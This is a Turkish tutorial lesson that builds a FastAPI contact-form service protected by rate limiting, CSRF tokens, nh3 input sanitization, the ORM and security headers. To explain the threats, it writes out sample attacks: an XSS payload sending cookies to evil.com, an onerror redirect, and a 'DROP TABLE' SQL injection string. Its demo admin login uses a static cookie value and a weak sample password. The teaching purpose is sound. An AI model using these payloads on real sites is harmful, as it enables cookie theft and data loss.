# Ders 4 — Güvenlik: Rate Limiting, CSRF ve Injection Koruması

> **Seviye:** Orta | **Süre:** 4-5 saat | **Proje:** Dışarıdan form gönderimi alan, saldırılara karşı korumalı bir iletişim formu servisi
>
> ⚠️ **Versiyon notu:** Tüm versiyonlar Mayıs 2025 itibarıyla resmi kaynaklardan kontrol edilmiştir.
>
> | Paket | Versiyon | Kaynak |
> |---|---|---|
> | `fastapi[standard]` | `0.115.12` | [pypi.org/project/fastapi](https://pypi.org/project/fastapi) |
> | `sqlalchemy` | `2.0.40` | [pypi.org/project/SQLAlchemy](https://pypi.org/project/SQLAlchemy) |
> | `pydantic-settings` | `2.9.1` | [pypi.org/project/pydantic-settings](https://pypi.org/project/pydantic-settings) |
> | `jinja2` | `3.1.6` | [pypi.org/project/Jinja2](https://pypi.org/project/Jinja2) |
> | `slowapi` | `0.1.9` | [pypi.org/project/slowapi](https://pypi.org/project/slowapi) |
> | `nh3` | `0.3.3` | [pypi.org/project/nh3](https://pypi.org/project/nh3) |

---

## Paket Seçimi Hakkında Önemli Not

Eski kaynaklarda HTML temizleme için `bleach` görürsün. **Kullanma.**

`bleach`, dayandığı `html5lib` kütüphanesi bakımsız kaldığı için Ocak 2023'te resmi olarak deprecated ilan edildi. Yerini `nh3` aldı. `nh3`, Rust tabanlı Ammonia kütüphanesinin Python bağlantısıdır — `bleach`'ten 20 kat daha hızlı ve aktif olarak geliştirilmektedir.

---

## Bu Derste Ne Öğreneceksin?

- **Rate limiting** nedir, neden gereklidir, `slowapi` ile nasıl uygulanır
- **CSRF** nedir, HTML formlarında nasıl korunulur
- **XSS** nedir, `nh3` ile kullanıcı girdisi nasıl temizlenir
- **SQL Injection** nedir, SQLAlchemy ORM neden korur
- **Güvenlik başlıkları** nelerdir, FastAPI middleware ile nasıl eklenir
- Tüm bu kavramları gerçek bir projede bir arada kullanmak

---

## Saldırı Türlerini Anlamak

Kod yazmadan önce neye karşı korunduğumuzu bilmek gerekiyor. Her birini somutlaştıralım.

### Brute Force / Flood Saldırısı

```
Saldırgan → /iletisim endpoint'ine saniyede 1000 istek gönderir
Sonuç     → Sunucu çöker veya spam mesajlarla dolup taşar
Çözüm     → Rate limiting: "Bu IP'den dakikada en fazla 5 istek"
```

### CSRF (Cross-Site Request Forgery)

```
Kullanıcı → senin sitenle oturum açık
Saldırgan → farklı bir sitede gizli bir form koyar
           <form action="https://senin-siten.com/iletisim" method="POST">
           Kullanıcı o siteyi ziyaret edince form otomatik gönderilir
           Tarayıcı cookie'leri otomatik ekler → istek senin sitenmiş gibi görünür
Çözüm     → CSRF token: Form'a sadece senin oluşturduğun gizli bir token ekle
            Başka siteden gelen istekte bu token olmaz → reddet
```

### XSS (Cross-Site Scripting)

```
Saldırgan → forma şunu gönderir:
            Ad: <script>document.location='https://evil.com/?c='+document.cookie</script>
Sunucu    → bunu veritabanına kaydeder, sayfada gösterir
Ziyaretçi → sayfayı açar, script çalışır, cookie'leri çalınır
Çözüm     → Kullanıcı girdisinden HTML/script etiketlerini temizle (nh3)
            veya template'de otomatik escape et (Jinja2 bunu yapar, {{ degisken }})
```

### SQL Injection

```
Saldırgan → isim alanına şunu yazar:
            '; DROP TABLE mesajlar; --
Ham SQL   → SELECT * FROM mesajlar WHERE isim = ''; DROP TABLE mesajlar; --'
Sonuç     → Tablo silinir
Çözüm     → ORM kullan (SQLAlchemy parametreleri otomatik escape eder)
            Ham string birleştirme ile SQL yazma
```

---

## Proje: İletişim Formu Servisi

Proje şu işlevi yapacak:
- Herkes form doldurup mesaj gönderebilir
- Admin sayfasında gelen mesajlar listelenir (basit şifre korumalı)
- Rate limiting, CSRF token, XSS temizleme, güvenlik başlıkları uygulanır

```
iletisim-formu/
│
├── app/
│   ├── __init__.py
│   ├── main.py
│   ├── models.py
│   ├── database.py
│   ├── security.py       # CSRF token, rate limiter, güvenlik başlıkları
│   └── sanitizer.py      # XSS temizleme (nh3)
│
├── templates/
│   ├── base.html
│   ├── form.html         # Kamuya açık iletişim formu
│   ├── tesekkur.html     # Form gönderim sonrası
│   ├── admin_giris.html  # Admin giriş sayfası
│   └── admin_panel.html  # Mesajlar listesi
│
├── Dockerfile
├── docker-compose.yml
├── requirements.txt
├── .env
├── .env.example
└── .gitignore
```

```bash
mkdir iletisim-formu
cd iletisim-formu
mkdir -p app templates
touch app/__init__.py app/main.py app/models.py \
app/database.py app/security.py app/sanitizer.py
touch templates/base.html templates/form.html templates/tesekkur.html \
templates/admin_giris.html templates/admin_panel.html
touch Dockerfile docker-compose.yml requirements.txt .env .env.example .gitignore
```

---

## Bağımlılıklar

`requirements.txt`:

```
fastapi[standard]==0.115.12
sqlalchemy==2.0.40
pydantic-settings==2.9.1
jinja2==3.1.6
slowapi==0.1.9
nh3==0.3.3
```

---

## Docker Dosyaları

`Dockerfile`:

```dockerfile
FROM python:3.12-slim
WORKDIR /app
COPY requirements.txt .
RUN pip install --no-cache-dir -r requirements.txt
COPY . .
EXPOSE 8000
CMD ["uvicorn", "app.main:app", "--host", "0.0.0.0", "--port", "8000", "--reload"]
```

`docker-compose.yml`:

```yaml
services:
  api:
    build: .
    container_name: iletisim-formu-api
    ports:
      - "8000:8000"
    volumes:
      - .:/app
    env_file:
      - .env
    restart: unless-stopped
```

`.env`:

```
APP_NAME=İletişim Formu
DEBUG=true
DATABASE_URL=sqlite:///./iletisim.db
SECRET_KEY=gelistirme-icin-guclu-bir-anahtar-buraya-yaz
ADMIN_SIFRE=admin123
CSRF_TOKEN_EXPIRE_MINUTES=60
```

`.env.example`:

```
APP_NAME=İletişim Formu
DEBUG=true
DATABASE_URL=sqlite:///./iletisim.db
SECRET_KEY=buraya-en-az-32-karakter-guclu-anahtar-yaz
ADMIN_SIFRE=guclu-bir-sifre-yaz
CSRF_TOKEN_EXPIRE_MINUTES=60
```

`.gitignore`:

```
.env
__pycache__/
*.pyc
.venv/
*.db
*.sqlite3
.DS_Store
```

---

## Uygulama Kodu

### `app/database.py`

```python
from sqlalchemy import create_engine
from sqlalchemy.orm import sessionmaker, DeclarativeBase
from pydantic_settings import BaseSettings


class Settings(BaseSettings):
    app_name: str = "İletişim Formu"
    debug: bool = False
    database_url: str = "sqlite:///./iletisim.db"
    secret_key: str
    admin_sifre: str
    csrf_token_expire_minutes: int = 60

    model_config = {"env_file": ".env", "case_sensitive": False}


settings = Settings()

engine = create_engine(
    settings.database_url,
    connect_args={"check_same_thread": False}
)

SessionLocal = sessionmaker(autocommit=False, autoflush=False, bind=engine)


class Base(DeclarativeBase):
    pass


def get_db():
    db = SessionLocal()
    try:
        yield db
    finally:
        db.close()
```

---

### `app/models.py`

```python
from datetime import datetime
from sqlalchemy import String, DateTime, Integer, Text, func, Boolean
from sqlalchemy.orm import Mapped, mapped_column
from app.database import Base


class Mesaj(Base):
    __tablename__ = "mesajlar"

    id: Mapped[int] = mapped_column(Integer, primary_key=True, index=True)
    isim: Mapped[str] = mapped_column(String(100), nullable=False)
    email: Mapped[str] = mapped_column(String(255), nullable=False)
    konu: Mapped[str] = mapped_column(String(200), nullable=False)
    icerik: Mapped[str] = mapped_column(Text, nullable=False)

    # Gönderenin IP adresi — rate limiting loglaması için
    ip_adresi: Mapped[str] = mapped_column(String(45), nullable=True)

    # Admin mesajı okuyup okumadı
    okundu: Mapped[bool] = mapped_column(Boolean, default=False)

    olusturulma_zamani: Mapped[datetime] = mapped_column(
        DateTime, server_default=func.now()
    )

    def __repr__(self) -> str:
        return f"<Mesaj {self.isim}: {self.konu[:30]}>"
```

---

### `app/sanitizer.py`

```python
import nh3


def metin_temizle(girdi: str) -> str:
    """
    Kullanıcıdan gelen düz metin girdisini temizler.
    Tüm HTML etiketlerini kaldırır — XSS koruması.

    nh3.clean() varsayılan olarak güvenli HTML etiketlerine izin verir.
    tags=set() ile HİÇBİR etikete izin vermiyoruz — sadece düz metin kalır.
    """
    return nh3.clean(girdi, tags=set())


def html_temizle(girdi: str) -> str:
    """
    Kullanıcıdan gelen HTML içeriğini temizler.
    Sadece güvenli etiketlere izin verir.

    Bu fonksiyon, kullanıcıların sınırlı HTML yazmasına izin vermek
    istediğimizde kullanılır (örn: bold, italic, link).
    """
    return nh3.clean(
        girdi,
        tags={"p", "b", "i", "em", "strong", "a", "br"},
        attributes={"a": {"href"}},
    )
```

**`metin_temizle` vs Jinja2 auto-escape farkı:**

Jinja2 `{{ degisken }}` ile ekranda gösterirken `<script>` gibi etiketleri otomatik `&lt;script&gt;` dönüştürür — bu XSS'e karşı iyi bir savunmadır. Peki neden `nh3` da kullanıyoruz?

Çünkü Jinja2 sadece *gösterirken* korur. Ama sen veriyi veritabanına kaydediyorsun. Yarın bu veriyi başka bir sistemde (email, PDF, API) kullanırsan Jinja2 orada olmayacak. Kaynakta temizlemek daha güvenlidir.

---

### `app/security.py`

```python
import secrets
import hmac
from datetime import datetime, timedelta, timezone
from fastapi import Cookie, HTTPException, Request, status
from slowapi import Limiter
from slowapi.util import get_remote_address

from app.database import settings


# ─── Rate Limiter ─────────────────────────────────────────────────────────────

# get_remote_address: İstemcinin IP adresini döndürür
# Bu IP bazlı rate limiting yapar — aynı IP çok fazla istek atarsa bloklanır
limiter = Limiter(key_func=get_remote_address)


# ─── CSRF Token ───────────────────────────────────────────────────────────────

def csrf_token_olustur() -> str:
    """
    Kriptografik olarak güvenli, tahmin edilemez bir CSRF token üretir.
    32 byte = 64 karakter hex string.
    """
    return secrets.token_hex(32)


def csrf_token_dogrula(
    form_token: str | None,
    cookie_token: str | None
) -> bool:
    """
    Form'dan gelen token ile cookie'deki token'ı karşılaştırır.

    hmac.compare_digest neden == kullanmıyoruz?
    Normal string karşılaştırması (==) timing saldırısına açıktır:
    İlk karakterde farklılık bulursa anında döner, son karakterde bulursa
    geç döner. Saldırgan bu süre farkından token'ı tahmin edebilir.
    hmac.compare_digest her zaman aynı sürede karşılaştırır.
    """
    if not form_token or not cookie_token:
        return False
    return hmac.compare_digest(form_token, cookie_token)


def csrf_dogrulama_yap(
    csrf_token: str | None = Cookie(default=None),
    form_csrf_token: str | None = None
) -> None:
    """
    FastAPI bağımlılığı olarak kullanılacak CSRF doğrulayıcı.
    Token geçersizse 403 fırlatır.
    """
    if not csrf_token_dogrula(form_csrf_token, csrf_token):
        raise HTTPException(
            status_code=status.HTTP_403_FORBIDDEN,
            detail="Geçersiz veya eksik CSRF token. Lütfen sayfayı yenileyin."
        )


# ─── Güvenlik Başlıkları Middleware ───────────────────────────────────────────

async def guvenlik_basliklari_ekle(request: Request, call_next):
    """
    Her HTTP yanıtına güvenlik başlıkları ekleyen middleware.

    Middleware = Her isteği ve yanıtı kesen ara katman.
    call_next(request) = bir sonraki aşamayı (route fonksiyonu) çalıştır.
    """
    yanit = await call_next(request)

    # Tarayıcı bu siteyi iframe içine alamaz — clickjacking koruması
    yanit.headers["X-Frame-Options"] = "DENY"

    # Tarayıcı Content-Type'ı tahmin etmeye çalışmasın — MIME sniffing koruması
    yanit.headers["X-Content-Type-Options"] = "nosniff"

    # Sadece HTTPS üzerinden erişilsin (production'da aktif et)
    # yanit.headers["Strict-Transport-Security"] = "max-age=31536000"

    # Hangi kaynaklardan içerik yüklenebileceğini kısıtla
    # 'self' = sadece aynı domain, cdn.jsdelivr.net = Tailwind ve HTMX için
    yanit.headers["Content-Security-Policy"] = (
        "default-src 'self'; "
        "script-src 'self' 'unsafe-inline' cdn.jsdelivr.net; "
        "style-src 'self' 'unsafe-inline' cdn.jsdelivr.net; "
    )

    return yanit


# ─── Admin Kimlik Doğrulama ───────────────────────────────────────────────────

def admin_dogrula(
    admin_oturumu: str | None = Cookie(default=None)
) -> bool:
    """
    Admin oturum cookie'sini doğrular.
    Geçersizse 401 fırlatır.
    """
    if not admin_oturumu or admin_oturumu != "admin_giris_yapti":
        raise HTTPException(
            status_code=status.HTTP_401_UNAUTHORIZED,
            detail="Admin girişi gerekli"
        )
    return True
```

---

### `app/main.py`

```python
from fastapi import FastAPI, Depends, Request, Form, status, Cookie
from fastapi.responses import HTMLResponse, RedirectResponse
from fastapi.templating import Jinja2Templates
from fastapi.middleware.cors import CORSMiddleware
from slowapi import _rate_limit_exceeded_handler
from slowapi.errors import RateLimitExceeded
from slowapi.middleware import SlowAPIMiddleware
from sqlalchemy.orm import Session

from app.database import engine, get_db, Base, settings
from app.models import Mesaj
from app.security import (
    limiter,
    csrf_token_olustur,
    csrf_token_dogrula,
    guvenlik_basliklari_ekle,
    admin_dogrula,
)
from app.sanitizer import metin_temizle

Base.metadata.create_all(bind=engine)

app = FastAPI(
    title=settings.app_name,
    # Production'da /docs ve /redoc'u kapat
    docs_url="/docs" if settings.debug else None,
    redoc_url=None,
)

# Rate limiter'ı uygulamaya bağla
app.state.limiter = limiter
app.add_exception_handler(RateLimitExceeded, _rate_limit_exceeded_handler)
app.add_middleware(SlowAPIMiddleware)

# Güvenlik başlıkları middleware — her yanıta otomatik eklenir
app.middleware("http")(guvenlik_basliklari_ekle)

templates = Jinja2Templates(directory="templates")


# ─── Kamuya Açık Form ─────────────────────────────────────────────────────────

@app.get("/", response_class=HTMLResponse)
@limiter.limit("30/minute")        # Sayfayı dakikada 30'dan fazla yükleme
async def form_sayfasi(request: Request):
    """
    İletişim formunu gösterir.
    Her gösterimde yeni bir CSRF token üretilir ve cookie'ye yazılır.
    """
    csrf_token = csrf_token_olustur()

    yanit = templates.TemplateResponse(
        request=request,
        name="form.html",
        context={"csrf_token": csrf_token}
    )

    # CSRF token'ı cookie'ye yaz
    yanit.set_cookie(
        key="csrf_token",
        value=csrf_token,
        httponly=True,      # JavaScript okuyamasın
        samesite="strict",  # Sadece aynı siteden gelen isteklerde gönderilsin
        max_age=settings.csrf_token_expire_minutes * 60,
    )
    return yanit


@app.post("/gonder", response_class=HTMLResponse)
@limiter.limit("5/minute")        # Forma dakikada en fazla 5 gönderim
async def form_gonder(
    request: Request,
    isim: str = Form(...),
    email: str = Form(...),
    konu: str = Form(...),
    icerik: str = Form(...),
    csrf_token_form: str = Form(...),       # Formdan gelen token
    csrf_token: str | None = Cookie(default=None),   # Cookie'deki token
    db: Session = Depends(get_db),
):
    """
    Form gönderimini işler.
    1. CSRF token doğrula
    2. Girdileri temizle (XSS)
    3. Veritabanına kaydet (SQLAlchemy = SQL injection yok)
    4. Teşekkür sayfasına yönlendir
    """
    # CSRF kontrolü
    if not csrf_token_dogrula(csrf_token_form, csrf_token):
        return templates.TemplateResponse(
            request=request,
            name="form.html",
            context={
                "hata": "Güvenlik doğrulaması başarısız. Sayfayı yenileyip tekrar deneyin.",
                "csrf_token": csrf_token_olustur()
            },
            status_code=403
        )

    # Tüm girdileri temizle — HTML etiketlerini sil
    # Bu SQL injection'a karşı da ek bir katman oluşturur
    temiz_isim = metin_temizle(isim)[:100]       # Model max uzunluğuna kısıt
    temiz_email = metin_temizle(email)[:255]
    temiz_konu = metin_temizle(konu)[:200]
    temiz_icerik = metin_temizle(icerik)

    # Boş alan kontrolü (temizledikten sonra)
    if not all([temiz_isim, temiz_email, temiz_konu, temiz_icerik]):
        return templates.TemplateResponse(
            request=request,
            name="form.html",
            context={
                "hata": "Tüm alanlar doldurulmalıdır.",
                "csrf_token": csrf_token_olustur()
            },
            status_code=400
        )

    # IP adresini al — loglama için
    ip = request.client.host if request.client else "bilinmiyor"

    # SQLAlchemy ORM ile kaydet — asla ham SQL string birleştirme yapma
    # ORM parametreleri otomatik escape eder → SQL injection imkansız
    yeni_mesaj = Mesaj(
        isim=temiz_isim,
        email=temiz_email,
        konu=temiz_konu,
        icerik=temiz_icerik,
        ip_adresi=ip,
    )
    db.add(yeni_mesaj)
    db.commit()

    # PRG (Post-Redirect-Get) pattern — sayfayı yenileyince tekrar gönderilmesin
    return RedirectResponse(url="/tesekkur", status_code=303)


@app.get("/tesekkur", response_class=HTMLResponse)
async def tesekkur_sayfasi(request: Request):
    return templates.TemplateResponse(request=request, name="tesekkur.html")


# ─── Admin Paneli ─────────────────────────────────────────────────────────────

@app.get("/admin/giris", response_class=HTMLResponse)
@limiter.limit("10/minute")       # Brute force koruması
async def admin_giris_sayfasi(request: Request):
    return templates.TemplateResponse(request=request, name="admin_giris.html")


@app.post("/admin/giris")
@limiter.limit("5/minute")        # Giriş denemesine çok daha sert limit
async def admin_giris(
    request: Request,
    sifre: str = Form(...)
):
    """
    Admin şifresini doğrular.
    
    Dikkat: Gerçek projede buraya da CSRF token eklenmelidir.
    Bu derste admin girişi basit tutuldu, odak form güvenliğinde.
    """
    # secrets.compare_digest: timing saldırısına karşı güvenli karşılaştırma
    import secrets
    if not secrets.compare_digest(sifre, settings.admin_sifre):
        return templates.TemplateResponse(
            request=request,
            name="admin_giris.html",
            context={"hata": "Yanlış şifre"},
            status_code=401
        )

    yanit = RedirectResponse(url="/admin/panel", status_code=303)
    yanit.set_cookie(
        key="admin_oturumu",
        value="admin_giris_yapti",
        httponly=True,
        samesite="strict",
        max_age=3600   # 1 saat
    )
    return yanit


@app.get("/admin/panel", response_class=HTMLResponse)
@limiter.limit("60/minute")
async def admin_panel(
    request: Request,
    yetkili: bool = Depends(admin_dogrula),
    db: Session = Depends(get_db)
):
    mesajlar = (
        db.query(Mesaj)
        .order_by(Mesaj.olusturulma_zamani.desc())
        .all()
    )
    return templates.TemplateResponse(
        request=request,
        name="admin_panel.html",
        context={"mesajlar": mesajlar}
    )


@app.post("/admin/mesaj/{mesaj_id}/okundu")
@limiter.limit("60/minute")
async def mesaj_okundu_isaretle(
    request: Request,
    mesaj_id: int,
    yetkili: bool = Depends(admin_dogrula),
    db: Session = Depends(get_db)
):
    mesaj = db.query(Mesaj).filter(Mesaj.id == mesaj_id).first()
    if mesaj:
        mesaj.okundu = True
        db.commit()
    return RedirectResponse(url="/admin/panel", status_code=303)


@app.post("/admin/cikis")
async def admin_cikis():
    yanit = RedirectResponse(url="/admin/giris", status_code=303)
    yanit.delete_cookie("admin_oturumu")
    return yanit
```

---

## Template'ler

### `templates/base.html`

```html
<!DOCTYPE html>
<html lang="tr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>{% block title %}İletişim{% endblock %}</title>
    <script src="https://cdn.jsdelivr.net/npm/@tailwindcss/browser@4"></script>
    <script src="https://cdn.jsdelivr.net/npm/htmx.org@2.0.10/dist/htmx.min.js"
            integrity="sha384-H5SrcfygHmAuTDZphMHqBJLc3FhssKjG7w/CeCpFReSfwBWDTKpkzPP8c+cLsK+V"
            crossorigin="anonymous"></script>
</head>
<body class="bg-gray-50 min-h-screen">
    <nav class="bg-white border-b border-gray-200 px-6 py-4">
        <div class="max-w-2xl mx-auto">
            <a href="/" class="text-lg font-bold text-blue-600">✉️ İletişim</a>
        </div>
    </nav>
    <main class="max-w-2xl mx-auto px-6 py-10">
        {% block content %}{% endblock %}
    </main>
</body>
</html>
```

---

### `templates/form.html`

```html
{% extends "base.html" %}
{% block title %}İletişim Formu{% endblock %}

{% block content %}
<div class="bg-white rounded-2xl shadow-sm border border-gray-100 p-8">
    <h1 class="text-2xl font-bold text-gray-800 mb-2">Bize Yazın</h1>
    <p class="text-gray-500 mb-6">Mesajınızı en kısa sürede yanıtlayacağız.</p>

    {% if hata %}
    <div class="bg-red-50 border border-red-200 rounded-lg p-4 mb-6 text-red-700 text-sm">
        ⚠️ {{ hata }}
    </div>
    {% endif %}

    <form action="/gonder" method="post" class="space-y-4">

        <!--
            CSRF Token: Gizli input olarak forma eklenir.
            Sunucunun ürettiği token, form gönderildiğinde
            cookie'deki token ile karşılaştırılır.
            Başka siteden gelen bir form gönderiminde bu token olmaz.
        -->
        <input type="hidden" name="csrf_token_form" value="{{ csrf_token }}">

        <div class="grid grid-cols-2 gap-4">
            <div>
                <label class="block text-sm font-medium text-gray-700 mb-1">Adınız</label>
                <input type="text" name="isim" required maxlength="100"
                       class="w-full border border-gray-300 rounded-lg px-4 py-2
                              focus:outline-none focus:ring-2 focus:ring-blue-500">
            </div>
            <div>
                <label class="block text-sm font-medium text-gray-700 mb-1">E-posta</label>
                <input type="email" name="email" required maxlength="255"
                       class="w-full border border-gray-300 rounded-lg px-4 py-2
                              focus:outline-none focus:ring-2 focus:ring-blue-500">
            </div>
        </div>

        <div>
            <label class="block text-sm font-medium text-gray-700 mb-1">Konu</label>
            <input type="text" name="konu" required maxlength="200"
                   class="w-full border border-gray-300 rounded-lg px-4 py-2
                          focus:outline-none focus:ring-2 focus:ring-blue-500">
        </div>

        <div>
            <label class="block text-sm font-medium text-gray-700 mb-1">Mesajınız</label>
            <textarea name="icerik" required rows="5" maxlength="5000"
                      class="w-full border border-gray-300 rounded-lg px-4 py-2
                             focus:outline-none focus:ring-2 focus:ring-blue-500
                             resize-none"></textarea>
        </div>

        <button type="submit"
                class="w-full bg-blue-600 hover:bg-blue-700 text-white
                       py-3 rounded-lg font-medium transition-colors cursor-pointer">
            Gönder
        </button>
    </form>
</div>
{% endblock %}
```

---

### `templates/tesekkur.html`

```html
{% extends "base.html" %}
{% block title %}Teşekkürler{% endblock %}

{% block content %}
<div class="bg-white rounded-2xl shadow-sm border border-gray-100 p-8 text-center">
    <div class="text-5xl mb-4">✅</div>
    <h1 class="text-2xl font-bold text-gray-800 mb-2">Mesajınız Alındı</h1>
    <p class="text-gray-500 mb-6">En kısa sürede size dönüş yapacağız.</p>
    <a href="/"
       class="inline-block bg-blue-600 hover:bg-blue-700 text-white
              px-6 py-2 rounded-lg font-medium transition-colors">
        Yeni Mesaj
    </a>
</div>
{% endblock %}
```

---

### `templates/admin_giris.html`

```html
{% extends "base.html" %}
{% block title %}Admin Girişi{% endblock %}

{% block content %}
<div class="bg-white rounded-2xl shadow-sm border border-gray-100 p-8 max-w-sm mx-auto">
    <h1 class="text-xl font-bold text-gray-800 mb-6">Admin Girişi</h1>

    {% if hata %}
    <div class="bg-red-50 border border-red-200 rounded-lg p-3 mb-4 text-red-700 text-sm">
        ⚠️ {{ hata }}
    </div>
    {% endif %}

    <form action="/admin/giris" method="post" class="space-y-4">
        <div>
            <label class="block text-sm font-medium text-gray-700 mb-1">Şifre</label>
            <input type="password" name="sifre" required autofocus
                   class="w-full border border-gray-300 rounded-lg px-4 py-2
                          focus:outline-none focus:ring-2 focus:ring-blue-500">
        </div>
        <button type="submit"
                class="w-full bg-gray-800 hover:bg-gray-900 text-white
                       py-2 rounded-lg font-medium transition-colors cursor-pointer">
            Giriş
        </button>
    </form>
</div>
{% endblock %}
```

---

### `templates/admin_panel.html`

```html
{% extends "base.html" %}
{% block title %}Admin Paneli{% endblock %}

{% block content %}
<div class="flex items-center justify-between mb-6">
    <h1 class="text-2xl font-bold text-gray-800">
        Mesajlar
        <span class="text-sm font-normal text-gray-500 ml-2">
            ({{ mesajlar | length }} adet)
        </span>
    </h1>
    <form action="/admin/cikis" method="post">
        <button type="submit"
                class="text-sm text-red-500 hover:text-red-700 cursor-pointer">
            Çıkış
        </button>
    </form>
</div>

{% if not mesajlar %}
<div class="bg-white rounded-xl border border-gray-100 p-8 text-center text-gray-400">
    Henüz mesaj yok.
</div>
{% endif %}

<div class="space-y-4">
{% for mesaj in mesajlar %}
<div class="bg-white rounded-xl border {% if not mesaj.okundu %}border-blue-200 bg-blue-50{% else %}border-gray-100{% endif %} p-5">
    <div class="flex items-start justify-between gap-4 mb-3">
        <div>
            <span class="font-semibold text-gray-800">{{ mesaj.isim }}</span>
            <span class="text-gray-400 text-sm ml-2">{{ mesaj.email }}</span>
            {% if not mesaj.okundu %}
            <span class="ml-2 bg-blue-100 text-blue-700 text-xs px-2 py-0.5 rounded-full">Yeni</span>
            {% endif %}
        </div>
        <div class="text-right shrink-0">
            <p class="text-xs text-gray-400">
                {{ mesaj.olusturulma_zamani.strftime('%d.%m.%Y %H:%M') }}
            </p>
            <p class="text-xs text-gray-300 font-mono">{{ mesaj.ip_adresi }}</p>
        </div>
    </div>

    <p class="text-sm font-medium text-gray-700 mb-1">📌 {{ mesaj.konu }}</p>

    <!--
        mesaj.icerik zaten nh3 ile temizlendi (sunucu tarafında).
        Jinja2 {{ }} ek olarak HTML escape yapar.
        İki katman koruma: kayıt anında + gösterim anında.
    -->
    <p class="text-gray-600 text-sm whitespace-pre-wrap">{{ mesaj.icerik }}</p>

    {% if not mesaj.okundu %}
    <form action="/admin/mesaj/{{ mesaj.id }}/okundu" method="post" class="mt-3">
        <button type="submit"
                class="text-xs text-blue-600 hover:underline cursor-pointer">
            Okundu işaretle
        </button>
    </form>
    {% endif %}
</div>
{% endfor %}
</div>
{% endblock %}
```

---

## Rate Limiting'i Test Etme

```bash
# Forma 6 kez hızlıca gönderim yap (limit: 5/dakika)
for i in {1..6}; do
  curl -s -o /dev/null -w "%{http_code}\n" \
    -X POST http://localhost:8000/gonder \
    -d "isim=Test&email=test@test.com&konu=Test&icerik=Merhaba&csrf_token_form=gecersiz"
done

# İlk 5'i 403 verir (CSRF token yanlış ama rate limit aşılmadı)
# 6. istek 429 Too Many Requests verir
```

---

## XSS Saldırısını Test Etme

Forma şunu yaz ve gönder:

```
İsim: <script>alert('XSS!')</script>
Konu: Test
İçerik: <img src=x onerror="document.location='https://evil.com'">
```

Admin panelinde gördüğün:

```
İsim:    (boş — script etiketi silindi)
İçerik:  (boş — img etiketi silindi)
```

`nh3.clean(girdi, tags=set())` tüm HTML etiketlerini kaldırdı. Veritabanında düz metin kaldı.

---

## SQL Injection'ı Anlamak

```python
# ❌ ASLA YAPMA — ham string birleştirme
isim = request.form["isim"]  # Saldırgan: "'; DROP TABLE mesajlar; --"
db.execute(f"SELECT * FROM mesajlar WHERE isim = '{isim}'")
# Sonuç: SELECT * FROM mesajlar WHERE isim = ''; DROP TABLE mesajlar; --'
# Tablo silindi.

# ✅ ORM kullan — parametreler otomatik escape edilir
db.query(Mesaj).filter(Mesaj.isim == isim).first()
# SQLAlchemy bunu şuna çevirir:
# SELECT * FROM mesajlar WHERE isim = ?  parametreler: ['; DROP TABLE...']
# Parametre string olarak işlenir, SQL komutu olarak değil.
```

---

## Güvenlik Başlıklarını Doğrulama

```bash
curl -I http://localhost:8000/
```

Yanıtta şunları görmelisin:

```
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
Content-Security-Policy: default-src 'self'; ...
```

---

## Neyi İyi Yaptık, Neyi Neden?

1. **`bleach` değil `nh3` kullandık.** `bleach` deprecated, `nh3` aktif ve 20x daha hızlı.

2. **Kaynakta temizledik.** Sadece gösterirken değil, veritabanına kaydetmeden önce temizledik. Veri başka sistemlerde kullanılırsa da güvenli.

3. **`hmac.compare_digest` kullandık.** Normal `==` karşılaştırması timing saldırısına açık. Küçük fark ama doğru alışkanlık.

4. **Production'da `/docs` kapattık.** `docs_url=None` ile swagger arayüzünü kapattık. Saldırgan API yapını göremez.

5. **Rate limit'i endpoint'e göre ayarladık.** Sayfa gösterimi için 30/dk, form gönderimi için 5/dk, admin girişi için 5/dk — her endpoint kendi riski oranında korunuyor.

6. **IP adresini logladık.** Anormal davranış fark edildiğinde kaynağı tespit edebilirsin.

---

## İsteğe Bağlı Geliştirmeler

- [ ] Admin girişine de CSRF token ekle
- [ ] Mesaj silme endpoint'i yaz
- [ ] Rate limit aşıldığında özel bir HTML sayfası göster (şu an JSON dönüyor)
- [ ] E-posta formatını Pydantic `EmailStr` ile doğrula (şu an sadece `str`)
- [ ] Spam içerik tespiti için basit bir kelime listesi filtresi ekle

---

## Özet

Bu derste şunları yaptın:

- Brute force, CSRF, XSS, SQL injection saldırılarını kavradı
- `slowapi` ile endpoint bazlı rate limiting uyguladı
- CSRF token: üret → cookie'ye yaz → formda gizli alan → karşılaştır
- `nh3` ile kullanıcı girdisini veritabanına yazmadan önce temizledi
- SQLAlchemy ORM'in SQL injection'ı nasıl engellediğini gördü
- Middleware ile güvenlik başlıkları ekledi

---

## Bir Sonraki Ders

**Ders 5: İleri Python — Async, Type Hints, Clean Code**

Bağımsız yeni bir proje: Hava durumu toplayıcı. Dış API'den veri çekme, async/await, önbelleğe alma (caching), ve kodunu bir seniörün yazdığı gibi gösterme.

---

*Güvenlik "bir kez yapıp bitirilen" bir şey değil. Her yeni özellik için "buna nasıl saldırılır?" diye sormayı alışkanlık edin.*
